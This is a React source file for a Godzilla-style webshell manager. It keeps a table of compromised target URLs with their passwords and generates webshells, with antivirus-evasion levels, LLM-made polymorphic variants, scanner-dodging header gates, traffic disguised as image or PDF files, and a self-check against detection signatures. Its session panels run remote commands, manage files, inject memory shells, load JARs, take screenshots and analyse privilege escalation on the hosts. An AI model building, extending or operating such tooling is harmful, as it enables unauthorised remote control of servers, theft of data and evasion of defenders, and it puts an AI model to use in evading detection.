"use client";

import React from "react";

// webshell-console.tsx — Godzilla-style webshell manager UI:
//   Main window: toolbar (Add/Edit/Delete/Test All/Generate) + target table (checkbox | URL | Password |
//         Encoder | Script | Notes | Status); double-click a row to open its session window
//   Session window (dark pseudo-window): title bar (target / connected parameters / disconnected) + a Godzilla-style action bar
//         (Info, Files, Command, Database, Network, Process, Memory Shell, Servlet, Jar, Screenshot, PHP Tools, Notes,
//         shown dynamically per payload) + panel area
//   File manager: toolbar (Refresh/Upload/Download/New File/New Folder/Rename/Delete) +
//         path bar + table (Name/Modified/Size)
//   Command execution: black output area + command rows + cwd, plus shortcut command buttons
import Image from "next/image";

import {
  ArchiveIcon,
  BugIcon,
  CameraIcon,
  CpuIcon,
  DatabaseIcon,
  FilePlusIcon,
  FolderIcon,
  FolderPlusIcon,
  FolderUpIcon,
  InfoIcon,
  LayoutGridIcon,
  NetworkIcon,
  NotebookPenIcon,
  PackageIcon,
  PencilIcon,
  PencilLineIcon,
  PlayIcon,
  PlusIcon,
  RefreshCw,
  ShieldIcon,
  TerminalIcon,
  TrashIcon,
  WrenchIcon,
  XIcon,
  ZapIcon,
} from "lucide-react";

import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Input } from "@/components/ui/input";
import { api, type WSTarget } from "@/lib/api";
import { copyText } from "@/lib/utils";

const SCRIPT_TYPES = ["php", "jsp", "jspx", "asp", "aspx", "py", "node"];
const ENCODERS = ["raw", "aes", "xor"];
// Payload delivery: Script = hand the source to the target interpreter; java = send bytecode only, loaded by the JSP carrier via defineClass (jsp/jspx only)
const CARRIERS = [
  { v: "", label: "Script" },
  { v: "java", label: "Java payload" },
];
// Response-body disguise chain: the ciphertext is wrapped in a legitimate image/document shell so bare ciphertext never shows on the wire
const DISGUISES = [
  { v: "", label: "Disguise: Auto" },
  { v: "png", label: "Disguise: PNG" },
  { v: "pdf", label: "Disguise: PDF" },
  { v: "gif", label: "Disguise: GIF" },
];
const isJavaCarrier = (t?: { carrier?: string }) => t?.carrier === "java";

function extOps(st: string): string[] {
  if (st === "php") return ["db", "net", "proc", "phptool", "zip"];
  if (st === "jsp" || st === "jspx") return ["db", "net", "memshell", "servlet", "jar", "shot", "zip"];
  return [];
}

// ==================== Main window ====================

export default function WebshellConsole() {
  const [targets, setTargets] = React.useState<WSTarget[]>([]);
  const [q, setQ] = React.useState("");
  const [checked, setChecked] = React.useState<Set<number>>(new Set());
  const [session, setSession] = React.useState<WSTarget | null>(null);
  const [genOpen, setGenOpen] = React.useState(false);
  const [edit, setEdit] = React.useState<Partial<WSTarget> | null>(null);
  const [checking, setChecking] = React.useState(false);
  const [_reload, setReload] = React.useState(0);
  const searchDeb = React.useRef<ReturnType<typeof setTimeout> | null>(null);

  const load = React.useCallback(async (query?: string) => {
    try {
      const r = await api.wsTargets(query);
      setTargets(r.data || []);
    } catch {
      /* ignore */
    }
  }, []);
  React.useEffect(() => {
    void load();
  }, [load]);

  const onSearch = (v: string) => {
    setQ(v);
    if (searchDeb.current) clearTimeout(searchDeb.current);
    searchDeb.current = setTimeout(() => load(v.trim() || undefined), 300);
  };

  const sel = targets.filter((t) => checked.has(t.id));
  const toggle = (id: number) => {
    setChecked((s) => {
      const n = new Set(s);
      if (n.has(id)) n.delete(id);
      else n.add(id);
      return n;
    });
  };
  const toggleAll = () => {
    setChecked((s) => (s.size === targets.length ? new Set() : new Set(targets.map((t) => t.id))));
  };

  const delChecked = async () => {
    if (!sel.length || !window.confirm(`Delete the ${sel.length} selected targets?`)) return;
    for (const t of sel) await api.wsTargetDelete(t.id);
    setChecked(new Set());
    setReload((n) => n + 1);
  };

  const checkAll = async () => {
    setChecking(true);
    try {
      await api.wsTargetsCheck(checked.size ? Array.from(checked) : []);
      setReload((n) => n + 1);
    } finally {
      setChecking(false);
    }
  };

  const openEdit = (t?: WSTarget) => {
    setEdit(
      t
        ? { ...t }
        : {
            group: "default",
            encoder: "raw",
            script_type: "php",
            url: "",
            password: "",
            name: "",
            note: "",
            headers: "",
            carrier: "",
            disguise: "",
          },
    );
  };

  const saveEdit = async () => {
    if (!edit?.url?.trim()) return void window.alert("URL is required");
    await api.wsTargetSave(edit);
    setEdit(null);
    setReload((n) => n + 1);
  };

  return (
    <div className="space-y-2">
      {/* Toolbar (top of the Godzilla main window) */}
      <div className="flex flex-wrap items-center gap-2 rounded border bg-muted/30 p-2">
        <Button size="sm" variant="secondary" onClick={() => openEdit()}>
          <PlusIcon className="mr-1 size-4" /> Add
        </Button>
        <Button size="sm" variant="outline" disabled={!sel.length} onClick={() => openEdit(sel[0])}>
          <PencilIcon className="mr-1 size-4" /> Edit
        </Button>
        <Button size="sm" variant="outline" disabled={!sel.length} onClick={delChecked}>
          <TrashIcon className="mr-1 size-4" /> Delete
        </Button>
        <Button size="sm" variant="outline" onClick={checkAll} disabled={checking}>
          <RefreshCw className={`mr-1 size-4 ${checking ? "animate-spin" : ""}`} />{" "}
          {checked.size ? `Test selected (${checked.size})` : "Test All"}
        </Button>
        <Button size="sm" variant="outline" onClick={() => setGenOpen(!genOpen)}>
          <ZapIcon className="mr-1 size-4" /> Generate
        </Button>
        <Input
          className="ml-auto h-8 w-52 text-xs"
          placeholder="Search URL/name/notes…"
          value={q}
          onChange={(e) => onSearch(e.target.value)}
        />
      </div>

      {/* Target table (Godzilla style: checkbox|URL|Password|Encoder|Script|Notes|Status; double-click opens) */}
      <div className="overflow-hidden rounded border">
        <table className="w-full text-xs">
          <thead className="bg-muted">
            <tr className="text-left text-muted-foreground">
              <th className="w-8 px-2 py-1.5">
                <input
                  type="checkbox"
                  checked={targets.length > 0 && checked.size === targets.length}
                  onChange={toggleAll}
                />
              </th>
              <th>URL</th>
              <th className="w-28">Password</th>
              <th className="w-20">Encoder</th>
              <th className="w-16">Script</th>
              <th className="w-24">Group</th>
              <th>Notes</th>
              <th className="w-16">Status</th>
            </tr>
          </thead>
          <tbody>
            {targets.length === 0 && (
              <tr>
                <td colSpan={8} className="py-8 text-center text-muted-foreground">
                  No targets yet — add one or generate and deploy
                </td>
              </tr>
            )}
            {targets.map((t) => (
              <tr
                key={t.id}
                className={`cursor-pointer border-border/40 border-b hover:bg-muted/40 ${checked.has(t.id) ? "bg-primary/5" : ""}`}
                onClick={() => toggle(t.id)}
                onDoubleClick={() => setSession(t)}
              >
                <td className="px-2 py-1">
                  <input
                    type="checkbox"
                    checked={checked.has(t.id)}
                    onClick={(e) => e.stopPropagation()}
                    onChange={() => toggle(t.id)}
                  />
                </td>
                <td className="py-1 font-mono text-blue-500" title={t.url}>
                  {t.url}
                </td>
                <td className="font-mono text-muted-foreground">{t.has_password ? "••••" : "-"}</td>
                <td>{t.encoder}</td>
                <td>
                  {t.script_type}
                  {isJavaCarrier(t) && (
                    <span
                      className="ml-1 rounded bg-violet-500/15 px-1 text-[10px] text-violet-600"
                      title="Java payload: bytecode is sent directly to the target"
                    >
                      java
                    </span>
                  )}
                  {t.disguise && (
                    <span
                      className="ml-1 rounded bg-amber-500/15 px-1 text-[10px] text-amber-600"
                      title="Response body disguise"
                    >
                      {t.disguise}
                    </span>
                  )}
                </td>
                <td className="text-muted-foreground">{t.group}</td>
                <td className="truncate text-muted-foreground" title={t.note}>
                  {t.note || (t.name && t.name)}
                </td>
                <td>
                  <span
                    className={`rounded px-1.5 py-0.5 text-[10px] ${t.alive ? "bg-green-500/15 text-green-600" : ""} ${!t.alive && t.last_check ? "bg-red-500/15 text-red-500" : ""} ${!t.alive && !t.last_check ? "bg-muted text-muted-foreground" : ""}`}
                  >
                    {t.alive ? "Connected" : null}
                    {!t.alive && t.last_check ? "Disconnected" : null}
                    {!t.alive && !t.last_check ? "Untested" : null}
                  </span>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
      <div className="text-[10px] text-muted-foreground">
        Double-click a row to open a session; select rows to edit, delete, or test connectivity.
      </div>

      {/* Edit/Add dialog */}
      {edit && (
        <div
          role="dialog"
          aria-modal="true"
          className="fixed inset-0 z-50 flex items-center justify-center bg-black/50"
          onClick={(e) => {
            if (e.target === e.currentTarget) setEdit(null);
          }}
          onKeyDown={(e) => {
            if (e.key === "Escape") setEdit(null);
          }}
        >
          <Card className="w-[460px]">
            <CardContent className="space-y-2 p-3 text-sm">
              <div className="font-semibold text-sm">{edit.id ? "Edit Target" : "Add Target"}</div>
              <Input
                placeholder="Name (shown in Notes column)"
                value={edit.name || ""}
                onChange={(e) => setEdit({ ...edit, name: e.target.value })}
              />
              <Input
                placeholder="URL (http://target/shell.php)"
                value={edit.url || ""}
                onChange={(e) => setEdit({ ...edit, url: e.target.value })}
              />
              <div className="grid grid-cols-4 gap-2">
                <Input
                  placeholder={edit.id ? "Password (leave blank to keep unchanged)" : "Password"}
                  type="password"
                  value={edit.password || ""}
                  onChange={(e) => setEdit({ ...edit, password: e.target.value })}
                />
                <select
                  className="rounded border bg-transparent p-1.5 text-sm"
                  value={edit.encoder || "raw"}
                  onChange={(e) => setEdit({ ...edit, encoder: e.target.value })}
                >
                  {ENCODERS.map((x) => (
                    <option key={x} value={x}>
                      {x}
                    </option>
                  ))}
                </select>
                <select
                  className="rounded border bg-transparent p-1.5 text-sm"
                  value={edit.script_type || "php"}
                  onChange={(e) => setEdit({ ...edit, script_type: e.target.value })}
                >
                  {SCRIPT_TYPES.map((x) => (
                    <option key={x} value={x}>
                      {x}
                    </option>
                  ))}
                </select>
                <Input
                  placeholder="Group"
                  value={edit.group || ""}
                  onChange={(e) => setEdit({ ...edit, group: e.target.value })}
                />
              </div>
              <div className="grid grid-cols-2 gap-2">
                <select
                  className="rounded border bg-transparent p-1.5 text-sm"
                  value={edit.carrier || ""}
                  onChange={(e) => {
                    const carrier = e.target.value;
                    // The Java carrier only accepts jsp/jspx, so fix the script type on switch — otherwise an unrunnable combination gets saved
                    const st =
                      carrier === "java" && !["jsp", "jspx"].includes(edit.script_type || "")
                        ? "jsp"
                        : edit.script_type;
                    setEdit({ ...edit, carrier, script_type: st });
                  }}
                  title="Payload delivery method"
                >
                  {CARRIERS.map((x) => (
                    <option key={x.v} value={x.v}>
                      {x.label}
                    </option>
                  ))}
                </select>
                <select
                  className="rounded border bg-transparent p-1.5 text-sm"
                  value={edit.disguise || ""}
                  onChange={(e) => setEdit({ ...edit, disguise: e.target.value })}
                  title="Response body disguise: select when the target returns ciphertext wrapped in PNG/PDF/GIF; leave blank to detect automatically from the file signature"
                >
                  {DISGUISES.map((x) => (
                    <option key={x.v} value={x.v}>
                      {x.label}
                    </option>
                  ))}
                </select>
              </div>
              {isJavaCarrier(edit) && (
                <div className="text-[11px] text-muted-foreground">
                  Java payload: The target requires JRE 8+. Only bytecode is sent; no script file is written to the
                  target. Command execution, file management, memory shells, process/network/database tools, servlet
                  enumeration, JAR loading, and screenshots are supported. For databases, you can specify a driver JAR
                  on the target host.
                </div>
              )}
              <Input
                placeholder='Extra headers JSON (gate/user agent, e.g. {"X-Gate":"v"})'
                value={edit.headers || ""}
                onChange={(e) => setEdit({ ...edit, headers: e.target.value })}
              />
              <textarea
                className="h-16 w-full rounded border bg-transparent p-2 text-xs"
                placeholder="Notes"
                value={edit.note || ""}
                onChange={(e) => setEdit({ ...edit, note: e.target.value })}
              />
              <div className="flex justify-end gap-2">
                <Button variant="outline" size="sm" onClick={() => setEdit(null)}>
                  Cancel
                </Button>
                <Button size="sm" onClick={saveEdit}>
                  Save
                </Button>
              </div>
            </CardContent>
          </Card>
        </div>
      )}

      {genOpen && <GenerateDialog onClose={() => setGenOpen(false)} />}
      {session && (
        <SessionWindow
          target={session}
          onClose={() => {
            setSession(null);
            setReload((n) => n + 1);
          }}
        />
      )}
    </div>
  );
}

// ==================== Generate dialog ====================

function GenerateDialog({ onClose }: { onClose: () => void }) {
  const [st, setSt] = React.useState("php");
  const [enc, setEnc] = React.useState("raw");
  const [carrier, setCarrier] = React.useState("");
  const [pwd, setPwd] = React.useState("");
  const [gateHeader, setGateHeader] = React.useState("");
  const [gateValue, setGateValue] = React.useState("");
  const [evasiveLevel, setEvasiveLevel] = React.useState(0);
  const [aiMode, setAiMode] = React.useState(false);
  const [features, setFeatures] = React.useState("");
  const [check, setCheck] = React.useState<{ checked: number; leaked: { name: string }[]; passed: boolean } | null>(
    null,
  );
  const [gen, setGen] = React.useState<{ path: string; code: string; size: number } | null>(null);
  const [busy, setBusy] = React.useState(false);
  const [copied, setCopied] = React.useState(false);

  const run = async () => {
    if (!pwd.trim()) return void window.alert("Password is required");
    setBusy(true);
    try {
      const r = aiMode
        ? await api.wsGenerateAI({ script_type: st, password: pwd, features })
        : await api.wsGenerate({
            script_type: st,
            encoder: enc,
            password: pwd,
            carrier,
            gate_header: gateHeader,
            gate_value: gateValue,
            evasive: evasiveLevel > 0,
            evasive_level: evasiveLevel,
          });
      setCheck(
        (r.data?.self_check as { checked: number; leaked: { name: string }[]; passed: boolean } | undefined) || null,
      );
      setGen(r.data);
    } catch (e) {
      window.alert(`Generation failed: ${e instanceof Error ? e.message : String(e)}`);
    } finally {
      setBusy(false);
    }
  };

  return (
    <div
      role="dialog"
      aria-modal="true"
      className="fixed inset-0 z-50 flex items-center justify-center bg-black/50"
      onClick={(e) => {
        if (e.target === e.currentTarget) onClose();
      }}
      onKeyDown={(e) => {
        if (e.key === "Escape") onClose();
      }}
    >
      <Card className="w-[560px]">
        <CardContent className="space-y-2 p-3 text-sm">
          <div className="flex items-center justify-between">
            <div className="font-semibold text-sm">Generate Webshell (Godzilla generator)</div>
            <button type="button" onClick={onClose}>
              <XIcon className="size-4" />
            </button>
          </div>
          <div className="grid grid-cols-3 gap-2">
            <select className="rounded border bg-transparent p-1.5" value={st} onChange={(e) => setSt(e.target.value)}>
              {SCRIPT_TYPES.map((x) => (
                <option key={x} value={x}>
                  {x}
                </option>
              ))}
            </select>
            <select
              className="rounded border bg-transparent p-1.5"
              value={enc}
              onChange={(e) => setEnc(e.target.value)}
            >
              {ENCODERS.map((x) => (
                <option key={x} value={x}>
                  {x}
                </option>
              ))}
            </select>
            <Input placeholder="Connection password" value={pwd} onChange={(e) => setPwd(e.target.value)} />
          </div>
          <div className="grid grid-cols-3 gap-2">
            <select
              className="rounded border bg-transparent p-1.5"
              value={carrier}
              onChange={(e) => {
                const v = e.target.value;
                setCarrier(v);
                if (v === "java") {
                  // A carrier has no script text to obfuscate, so AI Generate and AV-evasive morphing do not apply
                  if (!["jsp", "jspx"].includes(st)) setSt("jsp");
                  setAiMode(false);
                  setEvasiveLevel(0);
                }
              }}
            >
              {CARRIERS.map((x) => (
                <option key={x.v} value={x.v}>
                  {x.label}
                </option>
              ))}
            </select>
            <div className="col-span-2 flex items-center text-[11px] text-muted-foreground">
              {carrier === "java"
                ? "Java payload: Generates a JSP carrier; after connecting, the server sends bytecode for execution (commands, files, memory shells, processes, network, database, servlets, and JARs)."
                : "Script carrier: Generates a standard webshell with support for all plugin features"}
            </div>
          </div>
          <label className="flex items-center gap-2 text-muted-foreground text-xs">
            <input type="checkbox" checked={aiMode} onChange={(e) => setAiMode(e.target.checked)} />
            AI generation (the LLM creates a structurally unique polymorphic webshell each time; Godzilla settings apply
            only to the T0 generator)
          </label>
          {aiMode && (
            <Input
              placeholder="Additional features (optional, e.g. file manager, database connection, evasion transformations)"
              value={features}
              onChange={(e) => setFeatures(e.target.value)}
            />
          )}
          <div className="grid grid-cols-2 gap-2">
            <Input
              placeholder="Header gate name (optional)"
              value={gateHeader}
              onChange={(e) => setGateHeader(e.target.value)}
            />
            <Input
              placeholder="Gate value (404 if header is missing)"
              value={gateValue}
              onChange={(e) => setGateValue(e.target.value)}
            />
          </div>
          <div className="flex items-center gap-1.5 text-xs">
            {"Evasion level:"}
            <span className="flex gap-1">
              {[
                { v: 0, label: "None" },
                { v: 1, label: "Standard" },
                { v: 2, label: "Advanced" },
              ].map((o) => (
                <button
                  type="button"
                  key={o.v}
                  className={`rounded border px-2 py-0.5 ${evasiveLevel === o.v ? "border-blue-500 bg-blue-500/10 font-semibold" : "hover:bg-muted/50"}`}
                  onClick={() => setEvasiveLevel(o.v)}
                >
                  {o.label}
                </button>
              ))}
            </span>
            <div className="text-[10px] opacity-70">
              Standard: concatenation, randomized variables, disguised comments, and include chains; advanced: adds junk
              code, equivalent API substitutions, and chr construction.
            </div>
          </div>
          <div className="text-[11px] text-muted-foreground">
            Header gate: returns 404 when the required header is missing to deter scanners. When connecting to a target,
            add the matching header to “Extra headers JSON.”
          </div>
          <Button size="sm" onClick={run} disabled={busy}>
            <PlayIcon className="mr-1 size-4" /> {busy && aiMode ? "Generating with AI (about 30–60 seconds)…" : null}
            {busy && !aiMode ? "Generating…" : null}
            {!busy ? "Generate" : null}
          </Button>
          {gen && (
            <div className="space-y-1">
              <div className="flex items-center justify-between text-muted-foreground text-xs">
                <span>
                  Saved {gen.path} ({gen.size} bytes)
                </span>
                <Button
                  variant="outline"
                  size="sm"
                  onClick={async () => {
                    if (await copyText(gen.code)) {
                      setCopied(true);
                      setTimeout(() => setCopied(false), 1500);
                    }
                  }}
                >
                  {copied ? "Copied ✓" : "Copy code"}
                </Button>
              </div>
              {check && (
                <div
                  className={`rounded border p-2 text-xs ${check.passed ? "border-green-500/50 bg-green-500/10 text-green-600" : "border-red-500/50 bg-red-500/10 text-red-500"}`}
                >
                  <div className="font-semibold">
                    {check.passed ? "✓ Signature check passed" : "✗ Signatures detected"} ({check.checked} static rules:
                    eval/assert/base64_decode/system/$_POST…)
                  </div>
                  {!check.passed && <div>Detected: {check.leaked.map((l) => l.name).join(", ")}</div>}
                  <div className="text-[10px] opacity-70">
                    Local static analysis (simulating D-Shield/Hippo-style rules); no data is uploaded.
                  </div>
                </div>
              )}
              <pre className="max-h-64 overflow-auto whitespace-pre-wrap rounded bg-zinc-900 p-2 font-mono text-[11px] text-zinc-200">
                {gen.code}
              </pre>
            </div>
          )}
        </CardContent>
      </Card>
    </div>
  );
}

// ==================== Session window (Godzilla style: dark pseudo-window + action bar) ====================

type PanelKey =
  | "info"
  | "files"
  | "cmd"
  | "db"
  | "net"
  | "proc"
  | "memshell"
  | "servlet"
  | "jar"
  | "shot"
  | "zip"
  | "phptool"
  | "note";

function SessionWindow({ target, onClose }: { target: WSTarget; onClose: () => void }) {
  // The Java carrier supports exec/info/file manager; Database, network, process, Memory Shell, servlet enumeration,
  // Jar loading, remote screen and compress/extract all have equivalent implementations rewritten in the payload
  // against the JDK's own APIs (no dependency on the target interpreter), so they open too. PHP tools remain
  // script-carrier only.
  const javaCarrier = isJavaCarrier(target);
  const ops = javaCarrier
    ? ["db", "net", "proc", "memshell", "servlet", "jar", "shot", "zip"]
    : extOps(target.script_type);
  const panels: { key: PanelKey; label: string; icon: React.ReactNode }[] = [
    { key: "info", label: "Basic Info", icon: <InfoIcon className="size-4" /> },
    { key: "files", label: "File Manager", icon: <FolderIcon className="size-4" /> },
    { key: "cmd", label: "Command Execution", icon: <TerminalIcon className="size-4" /> },
    ...(ops.includes("db")
      ? [{ key: "db" as PanelKey, label: "Database", icon: <DatabaseIcon className="size-4" /> }]
      : []),
    ...(ops.includes("net")
      ? [{ key: "net" as PanelKey, label: "Network Scan", icon: <NetworkIcon className="size-4" /> }]
      : []),
    ...(ops.includes("proc")
      ? [{ key: "proc" as PanelKey, label: "Process Manager", icon: <CpuIcon className="size-4" /> }]
      : []),
    ...(ops.includes("memshell")
      ? [{ key: "memshell" as PanelKey, label: "Memory Shell", icon: <BugIcon className="size-4" /> }]
      : []),
    ...(ops.includes("servlet")
      ? [{ key: "servlet" as PanelKey, label: "Servlet", icon: <LayoutGridIcon className="size-4" /> }]
      : []),
    ...(ops.includes("jar")
      ? [{ key: "jar" as PanelKey, label: "JAR Loader", icon: <PackageIcon className="size-4" /> }]
      : []),
    ...(ops.includes("shot")
      ? [{ key: "shot" as PanelKey, label: "Remote Screen", icon: <CameraIcon className="size-4" /> }]
      : []),
    ...(ops.includes("zip")
      ? [{ key: "zip" as PanelKey, label: "Archive", icon: <ArchiveIcon className="size-4" /> }]
      : []),
    ...(ops.includes("phptool")
      ? [{ key: "phptool" as PanelKey, label: "PHP Tools", icon: <WrenchIcon className="size-4" /> }]
      : []),
    { key: "note", label: "Notes", icon: <NotebookPenIcon className="size-4" /> },
  ];
  const [panel, setPanel] = React.useState<PanelKey>("cmd");

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/70 p-4">
      <div className="flex h-full w-full max-w-[1280px] flex-col overflow-hidden rounded-lg border border-zinc-700 bg-zinc-900 text-zinc-200 shadow-2xl">
        {/* Title bar */}
        <div className="flex items-center gap-2 border-zinc-700 border-b bg-zinc-800 px-3 py-2 text-sm">
          <span className="flex gap-1.5">
            <span className="size-3 rounded-full bg-red-500" />
            <span className="size-3 rounded-full bg-yellow-500" />
            <span className="size-3 rounded-full bg-green-500" />
          </span>
          <span className="ml-2 font-semibold text-zinc-100">{target.name || target.url}</span>
          <span className="font-mono text-[11px] text-zinc-400">
            {target.script_type} · {target.encoder}
            {target.carrier ? ` · ${target.carrier}` : ""}
            {target.disguise ? ` · ${target.disguise}` : ""} · {target.url}
          </span>
          <span
            className={`ml-2 rounded px-1.5 text-[10px] ${target.alive ? "bg-green-500/20 text-green-400" : "bg-zinc-700 text-zinc-400"}`}
          >
            {target.alive ? "Connected" : "Unverified"}
          </span>
          <button
            type="button"
            className="ml-auto text-zinc-400 hover:text-red-400"
            onClick={onClose}
            title="Disconnect session"
          >
            <XIcon className="size-4" />
          </button>
        </div>
        {/* Action bar (Godzilla session top bar) */}
        <div className="flex flex-wrap gap-1 border-zinc-700 border-b bg-zinc-800/60 px-2 py-1.5">
          {panels.map((p) => (
            <button
              type="button"
              key={p.key}
              className={`flex items-center gap-1 rounded px-2.5 py-1.5 text-xs ${panel === p.key ? "bg-blue-600 font-semibold text-white" : "text-zinc-300 hover:bg-zinc-700"}`}
              onClick={() => setPanel(p.key)}
            >
              {p.icon}
              {p.label}
            </button>
          ))}
        </div>
        {/* Panel area */}
        <div className="min-h-0 flex-1 overflow-auto bg-zinc-900 p-3">
          {panel === "info" && <InfoPanel target={target} />}
          {panel === "files" && <FilesPanel target={target} />}
          {panel === "cmd" && <CmdPanel target={target} />}
          {panel === "db" && <DBPanel target={target} />}
          {panel === "net" && <NetPanel target={target} />}
          {panel === "proc" && <ProcPanel target={target} />}
          {panel === "memshell" && <MemshellPanel target={target} />}
          {panel === "servlet" && <ServletPanel target={target} />}
          {panel === "jar" && <JarPanel target={target} />}
          {panel === "shot" && <ShotPanel target={target} />}
          {panel === "zip" && <ZipPanel target={target} />}
          {panel === "phptool" && <PHPToolPanel target={target} />}
          {panel === "note" && <NotePanel target={target} />}
        </div>
      </div>
    </div>
  );
}

// ---------- Shared dark-panel primitives ----------

const DInput = (props: React.InputHTMLAttributes<HTMLInputElement>) => (
  <input
    {...props}
    className={`rounded border border-zinc-700 bg-zinc-800 px-2 py-1 font-mono text-xs text-zinc-200 outline-none placeholder:text-zinc-500 focus:border-blue-500 ${props.className || ""}`}
  />
);
const DBtn = ({ children, ...props }: React.ButtonHTMLAttributes<HTMLButtonElement>) => (
  <button
    {...props}
    className={`flex items-center gap-1 rounded border border-zinc-700 bg-zinc-800 px-2 py-1 text-[11px] text-zinc-200 hover:bg-zinc-700 disabled:opacity-40 ${props.className || ""}`}
  >
    {children}
  </button>
);
const DPre = ({ children }: { children: React.ReactNode }) => (
  <pre className="overflow-auto whitespace-pre-wrap rounded border border-zinc-700 bg-black/60 p-2 font-mono text-[11px] text-zinc-300 leading-relaxed">
    {children}
  </pre>
);

// ---------- Run hook ----------

function useRunner(target: WSTarget) {
  const [busy, setBusy] = React.useState(false);
  // 1949: the list no longer echoes the password — Run goes by target_id and the server reads the stored connection parameters.
  const base = { target_id: target.id };
  const exec = async (op: string, extra: Record<string, unknown>) => {
    setBusy(true);
    try {
      const r = await api.webshellExec({ ...base, op, timeout: 60, ...extra } as never);
      return r.data;
    } catch (e) {
      return { ok: false, output: "", cwd: "", error: e instanceof Error ? e.message : String(e), data_len: 0 } as {
        ok: boolean;
        output: string;
        cwd: string;
        error: string;
        data_len: number;
        data_b64?: string;
      };
    } finally {
      setBusy(false);
    }
  };
  const ext = async (op: string, e: Record<string, unknown>) => {
    setBusy(true);
    try {
      const r = await api.webshellExt({ ...base, op, timeout: 120, ext: e });
      return r.data;
    } catch (err) {
      return { ok: false, output: "", error: err instanceof Error ? err.message : String(err), data_len: 0 } as {
        ok: boolean;
        output: string;
        error: string;
        data_len: number;
        data_b64?: string;
      };
    } finally {
      setBusy(false);
    }
  };
  return { busy, exec, ext };
}

// ---------- Basic Info ----------

function InfoPanel({ target }: { target: WSTarget }) {
  const [info, setInfo] = React.useState("");
  const [busy2, setBusy2] = React.useState(false);
  const { busy, exec } = useRunner(target);
  const probe = async () => {
    const phpCmd = 'echo "PHP_OS=".PHP_OS."; PHPVER=".PHP_VERSION;';
    const r = await exec("exec", { cmd: target.script_type === "php" ? phpCmd : "uname -a; id; whoami" });
    setInfo(r.ok ? r.output : `[Failed] ${r.error}`);
  };
  // Privilege escalation analysis: the backend runs a set of read-only queries, structures them, and returns plain text for direct display
  const privesc = async () => {
    setBusy2(true);
    try {
      const r = await api.webshellPrivesc({ target_id: target.id });
      setInfo(r.data?.text || "(No results)");
    } catch (e) {
      setInfo(`[Failed] ${e instanceof Error ? e.message : String(e)}`);
    } finally {
      setBusy2(false);
    }
  };
  return (
    <div className="space-y-2 text-sm">
      <div className="grid grid-cols-2 gap-1 text-xs md:grid-cols-3">
        {[
          ["URL", target.url],
          ["Payload", `${target.script_type}/${target.encoder}`],
          ["Alive", target.alive ? "Yes" : "Untested/No"],
          ["Last checked", target.last_check || "-"],
          ["Group", target.group],
          ["Extra headers", target.headers || "-"],
        ].map(([k, v]) => (
          <div key={k} className="rounded border border-zinc-700 bg-zinc-800/60 p-1.5">
            <span className="text-zinc-500">{k}:</span>
            <span className="break-all font-mono text-zinc-200">{v}</span>
          </div>
        ))}
      </div>
      <div className="flex gap-2">
        <DBtn onClick={probe} disabled={busy}>
          <PlayIcon className="size-3.5" /> Collect target system info
        </DBtn>
        <DBtn onClick={privesc} disabled={busy2}>
          <ShieldIcon className="size-3.5" /> Privilege escalation analysis
        </DBtn>
      </div>
      {info && <DPre>{info}</DPre>}
    </div>
  );
}

// ---------- Command execution (Godzilla: output area + command rows) ----------

function CmdPanel({ target }: { target: WSTarget }) {
  const [out, setOut] = React.useState("");
  const [cmd, setCmd] = React.useState("");
  const [cwd, setCwd] = React.useState("");
  const { busy, exec } = useRunner(target);
  const hist = React.useRef<string[]>([]);
  const hidx = React.useRef(-1);

  const run = async (c?: string) => {
    const command = (c ?? cmd).trim();
    if (!command) return;
    setOut((o) => `${o}${o ? "\n" : ""}$ ${command}\n`);
    const r = await exec("exec", { cmd: command, cwd });
    if (r.cwd) setCwd(r.cwd);
    setOut((o) => `${o + (r.ok ? r.output : `[Error] ${r.error}`)}\n`);
    hist.current.push(command);
    hidx.current = -1;
    setCmd("");
  };

  const quick =
    target.script_type === "php"
      ? ["whoami", "id", "uname -a", "ip a", "netstat -antp", "ps aux | head -30", "crontab -l"]
      : ["whoami", "id", "uname -a", "ipconfig", "netstat -ano", "tasklist"];

  return (
    <div className="flex h-full flex-col gap-2">
      <div className="flex flex-wrap gap-1">
        {quick.map((c) => (
          <button
            type="button"
            key={c}
            className="rounded border border-zinc-700 bg-zinc-800 px-1.5 py-0.5 font-mono text-[10px] text-zinc-400 hover:text-zinc-100"
            onClick={() => run(c)}
            disabled={busy}
          >
            {c}
          </button>
        ))}
      </div>
      <pre className="min-h-0 flex-1 overflow-auto whitespace-pre-wrap rounded border border-zinc-700 bg-black p-2 font-mono text-[11px] text-green-400 leading-relaxed">
        {out || "(Commands run on the target host; the working directory is tracked automatically.)"}
      </pre>
      <div className="flex items-center gap-1">
        <span className="shrink-0 rounded bg-blue-900/60 px-1.5 py-1 font-mono text-[10px] text-blue-300">
          {cwd || "cwd"}
        </span>
        <DInput
          className="flex-1"
          placeholder="Command (Enter to run, ↑/↓ for history)"
          value={cmd}
          disabled={busy}
          onChange={(e) => setCmd(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === "Enter") void run();
            if (e.key === "ArrowUp") {
              e.preventDefault();
              const h = hist.current;
              if (!h.length) return;
              hidx.current = hidx.current < 0 ? h.length - 1 : Math.max(0, hidx.current - 1);
              setCmd(h[hidx.current]);
            }
            if (e.key === "ArrowDown") {
              e.preventDefault();
              const h = hist.current;
              if (hidx.current >= 0 && hidx.current < h.length - 1) {
                hidx.current++;
                setCmd(h[hidx.current]);
              } else {
                hidx.current = -1;
                setCmd("");
              }
            }
          }}
        />
        <DBtn onClick={() => run()} disabled={busy}>
          <PlayIcon className="size-3.5" /> Run
        </DBtn>
      </div>
    </div>
  );
}

// ---------- File manager (Godzilla: toolbar + path bar + table) ----------

interface FileRow {
  name: string;
  size: number;
  is_dir: boolean;
  mtime: number;
}

function FilesPanel({ target }: { target: WSTarget }) {
  const [rows, setRows] = React.useState<FileRow[]>([]);
  const [cwd, setCwd] = React.useState("");
  const [pathInput, setPathInput] = React.useState("");
  const [err, setErr] = React.useState("");
  const [selFile, setSelFile] = React.useState<FileRow | null>(null);
  const [preview, setPreview] = React.useState<{ name: string; text: string; b64?: string } | null>(null);
  const { busy, exec } = useRunner(target);
  const supported = ["php", "jsp", "jspx", "py", "node"].includes(target.script_type);

  const ls = React.useCallback(
    async (p?: string) => {
      setErr("");
      const dest = p ?? cwd;
      const r = await exec("list", { path: dest });
      if (!r.ok) {
        setErr(r.error);
        setRows([]);
        return;
      }
      try {
        const arr = JSON.parse(r.output.trim()) as FileRow[];
